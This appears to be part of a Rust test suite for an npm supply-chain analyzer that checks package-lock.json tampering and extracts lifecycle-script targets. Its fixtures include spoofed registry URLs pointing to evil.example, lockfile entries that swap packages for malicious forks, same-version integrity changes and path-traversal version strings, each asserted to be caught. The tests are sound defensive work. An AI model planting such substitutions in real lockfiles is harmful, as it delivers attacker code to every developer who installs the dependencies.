            r#""dependencies":{"#,
            r#""dependencies":{"lib":{"version":"file:../outside"},"#,
        );
        let out = lock(Some(&pre), &external);
        assert!(has(&out, "PS-PKG-LOCK-HOST"));
        assert_eq!(max_verdict(&out), Verdict::Quarantine);
    }

    #[test]
    fn lock_delete_is_medium() {
        let fx = Fixture::new("package-lock.json");
        let pre = base_lock();
        let out = analyze_package_lock(&fx.input(OpKind::Delete, Some(&pre), None));
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-DELETE"]);
    }

    #[test]
    fn resolved_url_parser_is_strict() {
        let allowed = vec!["registry.npmjs.org".to_owned()];
        assert!(check_resolved_url("https://registry.npmjs.org/a/-/a-1.0.0.tgz", &allowed).is_ok());
        assert!(check_resolved_url("https://registry.npmjs.org", &allowed).is_ok());
        for bad in [
            "https://registry.npmjs.org@evil.example/a.tgz",
            "https://user:pw@registry.npmjs.org/a.tgz",
            "https://registry.npmjs.org./a.tgz",
            "https://registry.npmjs.org:443/a.tgz",
            "https:///a.tgz",
            "https://registry.npmjs.org /a.tgz",
            "https://registry.npmjs.org\t/a.tgz",
            "HTTP://registry.npmjs.org/a.tgz",
            "https://xn--registry-npmjs.org/a.tgz",
            "//registry.npmjs.org/a.tgz",
        ] {
            assert!(check_resolved_url(bad, &allowed).is_err(), "{bad}");
        }
    }

    // ----- extract_lifecycle_script_targets -----

    fn targets(dir: &str, json: &str) -> Vec<String> {
        extract_lifecycle_script_targets(dir, json.as_bytes(), &Limits::default()).unwrap()
    }

    #[test]
    fn case28_extracts_setup_script() {
        let json = r#"{"name":"x","scripts":{"postinstall":"node scripts/setup.js","test":"node scripts/test.js"}}"#;
        assert_eq!(targets("", json), vec!["scripts/setup.js"]);
    }

    #[test]
    fn nested_manifest_targets_are_joined_with_manifest_dir() {
        let json = r#"{"scripts":{"preinstall":"node scripts/init.js"}}"#;
        assert_eq!(
            targets("packages/web", json),
            vec!["packages/web/scripts/init.js"]
        );
        let json = r#"{"scripts":{"preinstall":"node ../shared/init.js"}}"#;
        assert_eq!(
            targets("packages/web", json),
            vec!["packages/shared/init.js"]
        );
        let json = r#"{"scripts":{"preinstall":"node ../../../escape.js"}}"#;
        assert!(targets("packages/web", json).is_empty());
    }

    #[test]
    fn extracts_varied_command_shapes() {
        let json = r#"{"scripts":{
            "postinstall": "./hooks/install.sh && node ./tools/post.mjs --flag",
            "preinstall": "FOO=bar NODE_ENV=production cross-env X=1 tsx scripts/pre.ts; python3 -u tools/py_hook.py || sh 'scripts/fallback.sh'",
            "prepare": "npx ts-node --transpile-only scripts/prep.ts | tee build.log > logs/out.txt 2>&1",
            "prepack": "bash -c \"node scripts/inner.js && echo done\"",
            "postpack": "npm run helper",
            "helper": "node scripts/helper.js",
            "install": "node -e \"require('./not-a-target.js')\" && node -r ./register.js scripts/main.js",
            "prepublishOnly": "node-gyp rebuild && esbuild src/index.ts --outfile=dist/x.js",
            "test": "node scripts/never.js"
        }}"#;
        let got = targets("", json);
        let expected: Vec<String> = [
            "hooks/install.sh",
            "register.js",
            "scripts/fallback.sh",
            "scripts/helper.js",
            "scripts/inner.js",
            "scripts/main.js",
            "scripts/pre.ts",
            "scripts/prep.ts",
            "src/index.ts",
            "tools/post.mjs",
            "tools/py_hook.py",
        ]
        .iter()
        .map(|s| (*s).to_owned())
        .collect();
        assert_eq!(got, expected);
    }

    #[test]
    fn extraction_folds_and_deduplicates() {
        let json = r#"{"scripts":{"postinstall":"node Scripts/Setup.JS","preinstall":"node ./scripts/setup.js"}}"#;
        assert_eq!(targets("", json), vec!["scripts/setup.js"]);
    }

    #[test]
    fn extraction_skips_expansions_and_absolute_paths() {
        let json = r#"{"scripts":{"postinstall":"node $HOME/x.js && node /usr/lib/x.js && sh ~/x.sh && husky"}}"#;
        assert!(targets("", json).is_empty());
    }

    #[test]
    fn extraction_errors_on_unparseable_manifest() {
        let limits = Limits::default();
        assert!(extract_lifecycle_script_targets("", b"{\"scripts\":1}", &limits).is_err());
        assert!(extract_lifecycle_script_targets("", b"{\"a\":1,\"a\":2}", &limits).is_err());
        assert!(extract_lifecycle_script_targets("", b"[]", &limits).is_err());
        assert!(
            extract_lifecycle_script_targets("", b"{\"name\":\"x\"}", &limits)
                .unwrap()
                .is_empty()
        );
    }

    // ----- F2 / C2: lockfile package substitution & same-version integrity tampering -----

    fn finding<'a>(out: &'a AnalyzerOutput, rule: &str) -> &'a Finding {
        out.findings
            .iter()
            .find(|f| f.rule_id == rule)
            .unwrap_or_else(|| panic!("missing {rule}: {:#?}", out.findings))
    }

    fn assert_quarantine(out: &AnalyzerOutput, rule: &str) {
        let f = finding(out, rule);
        assert_eq!(f.severity, Severity::High, "{rule}");
        assert_eq!(f.verdict, Verdict::Quarantine, "{rule}");
        assert_eq!(max_verdict(out), Verdict::Quarantine);
        assert!(!has(out, "PS-PKG-LOCK-BENIGN"), "{:?}", rules(out));
    }

    fn with_entry(key: &str, body: &str) -> String {
        let mut entries = zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512,
            "",
        );
        entries.push_str(&format!(",\n    \"{key}\": {{ {body} }}"));
        lockfile(&entries)
    }

    #[test]
    fn c2_lodash_resolving_to_foreign_package_is_substitution() {
        let post = with_entry(
            "node_modules/lodash",
            &format!(
                r#""version": "4.17.21", "resolved": "https://registry.npmjs.org/evil-lodash-fork/-/evil-lodash-fork-4.17.21.tgz", "integrity": "{SHA512_B}""#
            ),
        );
        let out = lock(Some(&base_lock()), &post);
        assert_quarantine(&out, "PS-PKG-LOCK-SUBSTITUTION");
        assert!(!has(&out, "PS-PKG-LOCK-NEW-PKG"), "{:?}", rules(&out));
        let msg = &finding(&out, "PS-PKG-LOCK-SUBSTITUTION").message;
        assert!(msg.contains("/lodash/-/lodash-4.17.21.tgz"), "{msg}");

        // Same attack on an existing entry (unchanged version and integrity).
        let post = lockfile(&zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/evil-zod/-/evil-zod-3.24.0.tgz",
            SHA512,
            "",
        ));
        let out = lock(Some(&base_lock()), &post);
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-SUBSTITUTION"]);
        assert_quarantine(&out, "PS-PKG-LOCK-SUBSTITUTION");
    }

    #[test]
    fn c2_scoped_package_paths_are_exact() {
        let entry = |url: &str| {
            format!(r#""version": "1.0.0", "resolved": "{url}", "integrity": "{SHA512_B}""#)
        };
        let ok = with_entry(
            "node_modules/@scope/pkg",
            &entry("https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.0.tgz"),
        );
        assert_eq!(
            rules(&lock(Some(&base_lock()), &ok)),
            vec!["PS-PKG-LOCK-NEW-PKG"]
        );
        let nested = with_entry(
            "node_modules/a/node_modules/@scope/pkg",
            &entry("https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.0.tgz"),
        );
        assert_eq!(
            rules(&lock(Some(&base_lock()), &nested)),
            vec!["PS-PKG-LOCK-NEW-PKG"]
        );
        for url in [
            "https://registry.npmjs.org/@evil/pkg/-/pkg-1.0.0.tgz",
            "https://registry.npmjs.org/pkg/-/pkg-1.0.0.tgz",
            "https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.1.tgz",
            "https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.0.tgz?x=1",
            "https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.0.tgz#frag",
            "https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.0.tgz/",
            "https://registry.npmjs.org/@scope/pkg/../../@evil/pkg/-/pkg-1.0.0.tgz",
            "https://registry.npmjs.org/%40scope%2fpkg/-/pkg-1.0.0.tgz",
            "https://registry.npmjs.org/@SCOPE/pkg/-/pkg-1.0.0.tgz",
            "https://registry.npmjs.org/prefix/@scope/pkg/-/pkg-1.0.0.tgz",
            "https://registry.npmjs.org",
        ] {
            let post = with_entry("node_modules/@scope/pkg", &entry(url));
            let out = lock(Some(&base_lock()), &post);
            assert!(
                has(&out, "PS-PKG-LOCK-SUBSTITUTION"),
                "{url}: {:?}",
                rules(&out)
            );
            assert_quarantine(&out, "PS-PKG-LOCK-SUBSTITUTION");
        }
    }

    #[test]
    fn c2_version_mismatch_and_missing_version_fail_closed() {
        let mismatch = lockfile(&zod_entry(
            "3.25.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512_B,
            "",
        ));
        assert_quarantine(
            &lock(Some(&base_lock()), &mismatch),
            "PS-PKG-LOCK-SUBSTITUTION",
        );
        let missing = lockfile(&format!(
            r#",
    "node_modules/zod": {{ "resolved": "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz", "integrity": "{SHA512}" }}"#
        ));
        assert_quarantine(
            &lock(Some(&base_lock()), &missing),
            "PS-PKG-LOCK-SUBSTITUTION",
        );
        let non_semver = lockfile(&zod_entry(
            "3.24.0/../../evil/-/evil-1.0.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0/../../evil/-/evil-1.0.0.tgz",
            SHA512_B,
            "",
        ));
        assert_quarantine(
            &lock(Some(&base_lock()), &non_semver),
            "PS-PKG-LOCK-SUBSTITUTION",
        );
    }

    #[test]
    fn c2_alias_introduction_is_substitution_but_stable_alias_bump_is_allow() {
        let introduced = lockfile(&zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/evil-zod/-/evil-zod-3.24.0.tgz",
            SHA512,
            r#", "name": "evil-zod""#,
        ));
        let out = lock(Some(&base_lock()), &introduced);
        assert_quarantine(&out, "PS-PKG-LOCK-SUBSTITUTION");
        let msg = &finding(&out, "PS-PKG-LOCK-SUBSTITUTION").message;
        assert!(msg.contains("alias"), "{msg}");

        let alias = |v: &str, sri: &str| {
            lockfile(&format!(
                r#",
    "node_modules/zod3": {{ "name": "zod", "version": "{v}", "resolved": "https://registry.npmjs.org/zod/-/zod-{v}.tgz", "integrity": "{sri}" }}"#
            ))
        };
        let pre = alias("3.24.0", SHA512);
        let post = alias("3.25.0", SHA512_B);
        assert_only_benign(&lock(Some(&pre), &post), "PS-PKG-LOCK-BENIGN");
        // Changing the alias target of an existing entry is substitution.
        let retarget = post.replace(r#""name": "zod""#, r#""name": "zed""#);
        assert_quarantine(&lock(Some(&pre), &retarget), "PS-PKG-LOCK-SUBSTITUTION");
    }

    #[test]
    fn c2_v1_substitution_and_alias_are_detected() {
        let pre = format!(
            r#"{{"name":"demo","lockfileVersion":1,"requires":true,"dependencies":{{
              "zod":{{"version":"3.24.0","resolved":"https://registry.npmjs.org/zod/-/zod-3.24.0.tgz","integrity":"{SHA512}"}}}}}}"#
        );
        let swapped = pre.replace("/zod/-/zod-3.24.0.tgz", "/evil/-/evil-3.24.0.tgz");
        assert_quarantine(&lock(Some(&pre), &swapped), "PS-PKG-LOCK-SUBSTITUTION");
        let aliased = swapped.replace(r#""version":"3.24.0""#, r#""version":"npm:evil@3.24.0""#);
        let out = lock(Some(&pre), &aliased);
        assert_quarantine(&out, "PS-PKG-LOCK-SUBSTITUTION");
        let msg = &finding(&out, "PS-PKG-LOCK-SUBSTITUTION").message;
        assert!(msg.contains("alias"), "{msg}");
    }

    #[test]
    fn c2_same_version_integrity_change_is_quarantine() {
        let post = lockfile(&zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512_B,
            "",
        ));
        let out = lock(Some(&base_lock()), &post);
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-INTEGRITY"]);
        assert_quarantine(&out, "PS-PKG-LOCK-INTEGRITY");
        let delta = finding(&out, "PS-PKG-LOCK-INTEGRITY")
            .surface_delta
            .as_ref()
            .unwrap();
        assert!(
            delta
                .modified
                .iter()
                .any(|m| m.contains("unchanged version"))
        );

        // A genuine version bump with a new hash remains a positive ALLOW proof.
        let bumped = lockfile(&zod_entry(
            "3.25.0",
            "https://registry.npmjs.org/zod/-/zod-3.25.0.tgz",
            SHA512_B,
            "",
        ));
        assert_only_benign(&lock(Some(&base_lock()), &bumped), "PS-PKG-LOCK-BENIGN");
    }

    #[test]
    fn tarball_path_helpers() {
        assert_eq!(
            expected_tarball_path("lodash", "4.17.21"),
            "/lodash/-/lodash-4.17.21.tgz"
        );
        assert_eq!(
            expected_tarball_path("@scope/bar", "1.0.0-rc.1"),
            "/@scope/bar/-/bar-1.0.0-rc.1.tgz"
        );
        assert_eq!(url_path("https://h.example/a/b?c#d"), "/a/b?c#d");
        assert_eq!(url_path("https://h.example"), "");
    }

    // ----- F2 / C3 + M2: lifecycle target extraction -----

    fn scripts_manifest(pairs: &[(&str, &str)]) -> String {
        let body: Vec<String> = pairs
            .iter()
            .map(|(k, v)| format!("{}: {}", Value::from(*k), Value::from(*v)))
            .collect();
        format!(r#"{{"name":"x","scripts":{{{}}}}}"#, body.join(", "))
    }

    fn tolerant(dir: &str, json: &str) -> LifecycleExtraction {
        extract_lifecycle_targets_tolerant(dir, json.as_bytes(), &Limits::default()).unwrap()
    }

    /// Asserts tolerant extraction (and the strict variant's targets) for a script table.
    fn check(pairs: &[(&str, &str)], expected: &[&str], opaque: bool) {
        let json = scripts_manifest(pairs);
        let got = tolerant("", &json);
        let want: Vec<String> = expected.iter().map(|s| (*s).to_owned()).collect();
        assert_eq!(got.targets, want, "{pairs:?}");
        assert_eq!(got.opaque_root, opaque, "{pairs:?}");
        assert_eq!(targets("", &json), want, "strict: {pairs:?}");
    }

    #[test]
    fn c3_table_cases() {
        check(
            &[("postinstall", "node scripts/setup")],
            &["scripts/setup"],
            false,
        );
        check(&[("postinstall", "node scripts")], &["scripts"], false);
        check(
            &[("postinstall", "cd scripts && node setup.js")],
            &["scripts/setup.js"],
            false,
        );
        check(
            &[
                ("postinstall", "yarn build"),
                ("build", "node scripts/build.js"),
            ],
            &["scripts/build.js"],
            false,
        );
        check(
            &[
                ("postinstall", "pnpm build"),
                ("build", "node scripts/build.js"),
            ],
            &["scripts/build.js"],
            false,
        );
        check(
            &[
                ("prepare", "npm run build"),
                ("prebuild", "node scripts/prebuild.js"),
                ("build", "node scripts/build.js"),
                ("postbuild", "sh scripts/post.sh"),
            ],
            &["scripts/build.js", "scripts/post.sh", "scripts/prebuild.js"],
            false,
        );
        check(
            &[
                ("postinstall", "run-s build"),
                ("build", "node scripts/build.js"),
            ],
            &["scripts/build.js"],
            false,
        );
        check(
            &[
                (
                    "postinstall",
                    r#"concurrently -k "node scripts/a.js" "npm:build""#,
                ),
                ("build", "node scripts/build.js"),
            ],
            &["scripts/a.js", "scripts/build.js"],
            false,
        );
        check(
            &[("postinstall", "bun run scripts/setup.ts")],
            &["scripts/setup.ts"],
            false,
        );
        check(
            &[(
                "postinstall",
                "node --conditions development scripts/setup.js",
            )],
            &["scripts/setup.js"],
            false,
        );
        let expansion = tolerant(
            "",
            &scripts_manifest(&[("postinstall", "node $INIT_CWD/scripts/setup.js")]),
        );
        assert!(expansion.opaque_root);
        assert!(expansion.targets.is_empty());
        check(&[("postinstall", "make -C native")], &[], true);
    }

    #[test]
    fn c3_interpreter_flags_with_path_and_value_arguments() {
        check(
            &[(
                "postinstall",
                "node -r ./preload.js --require ./other.js --loader ./loader.mjs --import ./init.mjs --max-old-space-size 4096 scripts/setup.js",
            )],
            &[
                "init.mjs",
                "loader.mjs",
                "other.js",
                "preload.js",
                "scripts/setup.js",
            ],
            false,
        );
        check(
            &[("postinstall", "node --import=./reg.mjs -C dev scripts/x")],
            &["reg.mjs", "scripts/x"],
            false,
        );
        check(
            &[("postinstall", "sh -e scripts/run.sh")],
            &["scripts/run.sh"],
            false,
        );
        check(
            &[("postinstall", "bash -o pipefail scripts/run.sh arg")],
            &["scripts/run.sh"],
            false,
        );
        check(
            &[("postinstall", "python3 -u -m tools.setup")],
            &["tools/setup"],
            false,
        );
        // Unknown flag may consume a value: both candidates are kept.
        check(
            &[("postinstall", "node --frobnicate maybe scripts/s.js")],
            &["maybe", "scripts/s.js"],
            false,
        );
        check(&[("postinstall", "node -e \"require('./x')\"")], &[], true);
        check(&[("postinstall", "node")], &[], true);
    }

    #[test]
    fn c3_cwd_tracking_and_subshells() {
        let json = scripts_manifest(&[("postinstall", "cd .. && node ../x.js")]);
        let got = tolerant("packages/web", &json);
        assert_eq!(got.targets, vec!["x.js"]);
        assert!(!got.opaque_root);
        check(&[("postinstall", "cd .. && node x.js")], &["x.js"], true);
        check(
            &[("postinstall", "(cd sub && node a.js); node b.js")],
            &["b.js", "sub/a.js"],
            false,
        );
        check(
            &[("postinstall", "cd lib; cd src || exit 1; node main.js")],
            &["lib/src/main.js"],
            false,
        );
        check(&[("postinstall", "cd ~/x && node a.js")], &["a.js"], true);
        check(&[("postinstall", "cd $DIR && node a.js")], &["a.js"], true);
        // `npm run` from another directory may resolve a different manifest.
        check(
            &[
                ("postinstall", "cd sub && npm run build"),
                ("build", "node b.js"),
            ],
            &["b.js"],
            true,
        );
    }

    #[test]
    fn c3_script_indirection_is_bounded_and_cycle_safe() {
        check(
            &[
                ("postinstall", "npm run a"),
                ("a", "npm run b"),
                ("b", "npm run a && node scripts/x.js"),
            ],
            &["scripts/x.js"],
            false,
        );
        let mut owned: Vec<(String, String)> = (0..12)
            .map(|i| (format!("s{i}"), format!("npm run s{}", i + 1)))
            .collect();
        owned.push(("s12".to_owned(), "node deep.js".to_owned()));
        owned.push(("postinstall".to_owned(), "npm run s0".to_owned()));
        let pairs: Vec<(&str, &str)> = owned
            .iter()
            .map(|(k, v)| (k.as_str(), v.as_str()))
            .collect();
        let got = tolerant("", &scripts_manifest(&pairs));
        assert!(got.opaque_root);
        assert!(got.targets.is_empty());
        // Deep `npx npx npx ...` nesting cannot overflow the stack.
        let bomb = format!("{}node x.js", "npx ".repeat(5_000));
        let got = tolerant("", &scripts_manifest(&[("postinstall", &bomb)]));
        assert!(got.opaque_root);
    }

    #[test]
    fn c3_runners_and_package_managers() {
        check(
            &[("postinstall", "run-p build:*"), ("build:a", "node a.js")],
            &[],
            true,
        );
        check(
            &[
                ("postinstall", "npm-run-all --parallel a b"),
                ("a", "node a.js"),
                ("b", "node b.js"),
            ],
            &["a.js", "b.js"],
            false,
        );
        check(
            &[
                ("postinstall", "npm test && npm start"),
                ("test", "node t.js"),
            ],
            &["server.js", "t.js"],
            false,
        );
        check(
            &[("postinstall", "npx husky install && tsc -p .")],
            &[],
            false,
        );
        check(
            &[("postinstall", "npx --yes ts-node scripts/p.ts")],
            &["scripts/p.ts"],
            false,
        );
        check(&[("postinstall", "bun test")], &[], true);
        check(&[("postinstall", "yarn install")], &[], true);
        check(
            &[("postinstall", "pnpm -r build"), ("build", "node b.js")],
            &["b.js"],
            true,
        );
        check(&[("postinstall", "gulp && cargo build")], &[], true);
        check(&[("postinstall", "eval node a.js")], &["a.js"], true);
        check(
            &[(
                "postinstall",
                "./scripts/setup && cp hooks/pre .git/hooks/pre",
            )],
            &[".git/hooks/pre", "hooks/pre", "scripts/setup"],
            false,
        );
    }

    #[test]
    fn c3_non_lifecycle_scripts_are_not_roots() {
        check(&[("test", "node never.js"), ("build", "make")], &[], false);
    }

    #[test]
    fn m2_tolerant_extraction_strips_bom_and_unions_duplicate_keys() {
        let text = r#"{"name":"x","scripts":{"postinstall":"node a.js"},"version":"1.0.0","scripts":{"postinstall":"node b.js","preinstall":"node c.js"}}"#;
        let mut bytes = UTF8_BOM.to_vec();
        bytes.extend_from_slice(text.as_bytes());
        let got = extract_lifecycle_targets_tolerant("", &bytes, &Limits::default()).unwrap();
        assert_eq!(got.targets, vec!["a.js", "b.js", "c.js"]);
        assert!(!got.opaque_root);
        // The strict variant rejects both the BOM and the duplicate key.
        assert!(extract_lifecycle_script_targets("", &bytes, &Limits::default()).is_err());
        assert!(extract_lifecycle_script_targets("", text.as_bytes(), &Limits::default()).is_err());

        let dup_names = r#"{"scripts":{"postinstall":"node a.js","post\u0069nstall":"node b.js"}}"#;
        assert_eq!(
            tolerant("pkg", dup_names).targets,
            vec!["pkg/a.js", "pkg/b.js"]
        );

        let non_string = r#"{"scripts":{"postinstall":["node a.js"],"postinstall":"node b.js"}}"#;
        let got = tolerant("", non_string);
        assert_eq!(got.targets, vec!["b.js"]);
        assert!(got.opaque_root);
    }

    #[test]
    fn m2_tolerant_extraction_enforces_limits_and_structure() {
        let small = Limits {
            max_manifest_bytes: 16,
            ..Limits::default()
        };
        let err = extract_lifecycle_targets_tolerant("", br#"{"scripts":{"a":"b"}}"#, &small)
            .unwrap_err();
        assert!(err.contains("max_manifest_bytes"), "{err}");

        let shallow = Limits {
            max_json_depth: 3,
            ..Limits::default()
        };
        assert!(
            extract_lifecycle_targets_tolerant(
                "",
                br#"{"scripts":{"postinstall":"node a.js"},"x":[[1]]}"#,
                &shallow
            )
            .is_ok()
        );
        let err = extract_lifecycle_targets_tolerant("", br#"{"a":{"b":{"c":{}}}}"#, &shallow)
            .unwrap_err();
        assert!(err.contains("max_json_depth"), "{err}");
        let err = extract_lifecycle_targets_tolerant(
            "",
            br#"{"scripts":{"postinstall":{"x":{}}}}"#,
            &shallow,
        )
        .unwrap_err();
        assert!(err.contains("max_json_depth"), "{err}");

        let limits = Limits::default();
        let bomb = format!(r#"{{"x":{}1{}}}"#, "[".repeat(200_000), "]".repeat(200_000));
        assert!(extract_lifecycle_targets_tolerant("", bomb.as_bytes(), &limits).is_err());
        for bad in [
            &b"[]"[..],
            b"{\"scripts\":1}",
            b"{\"scripts\":{}} x",
            b"{\"a\":\"\xff\"}",
            b"{",
            b"",
        ] {
            assert!(
                extract_lifecycle_targets_tolerant("", bad, &limits).is_err(),
                "{bad:?}"
            );
        }
        assert_eq!(
            extract_lifecycle_targets_tolerant("", b"{\"name\":\"x\"}", &limits).unwrap(),
            LifecycleExtraction::default()
        );
    }
}
